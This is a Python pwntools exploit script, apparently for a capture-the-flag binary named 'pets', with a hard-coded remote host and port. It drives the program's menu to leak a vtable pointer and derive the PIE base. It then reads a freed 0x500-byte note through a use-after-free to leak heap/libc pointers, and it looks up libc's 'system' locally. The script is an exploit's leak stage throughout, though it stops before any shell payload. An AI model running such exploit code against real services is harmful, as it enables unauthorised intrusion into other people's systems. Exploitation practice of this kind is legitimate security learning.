#!/usr/bin/env python3
from pwn import *

context.binary = ELF('./pets', checksec=False)
context.log_level = 'info'

HOST, PORT = '169.58.126.107', 5007


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process('./pets')


io = start()
io.recvuntil(b'> ')


def add_pet(idx, kind, name):
    io.sendline(b'1')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Kind (0=cat, 1=dog): ')
    io.sendline(str(kind).encode())
    io.recvuntil(b'Name: ')
    io.sendline(name)
    io.recvuntil(b'> ')


def leak_vptr(idx):
    io.sendline(b'9')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    line = io.recvline()
    io.recvuntil(b'> ')
    return int(line.strip(), 16)


def add_note(idx, size, content=b'A'):
    io.sendline(b'5')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Size: ')
    io.sendline(str(size).encode())
    io.recvuntil(b'Content: ')
    io.send(content)
    io.recvuntil(b'> ')


def remove_note(idx):
    io.sendline(b'6')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'> ')


def peek_note(idx, nbytes=0x20):
    io.sendline(b'7')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Note: ')
    data = io.recvn(nbytes)
    io.recvline()
    io.recvuntil(b'> ')
    return data


add_pet(0, 0, b'AAAA')
vptr = leak_vptr(0)
log.info('vptr leak: %#x', vptr)
base = vptr - 0x4cb0
log.info('PIE base: %#x', base)

add_note(0, 0x500, b'A')
remove_note(0)
data = peek_note(0)
log.info('note leak: %s', data.hex())
fd = u64(data[0:8])
bk = u64(data[8:16])
log.info('fd=%#x bk=%#x', fd, bk)
if fd:
    log.info('libc-ish base candidate: %#x', fd - 0x21ac0)

# quick local exploit test with puts (no libc needed): call puts(obj+0x10)
if not args.REMOTE:
    libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
    log.info('local system: %#x', libc.symbols.get('system', 0))
    try:
        log.info('local main_arena sym: %#x', libc.symbols.get('main_arena', 0))
    except Exception as e:
        log.info('no main_arena sym: %s', e)

io.close()
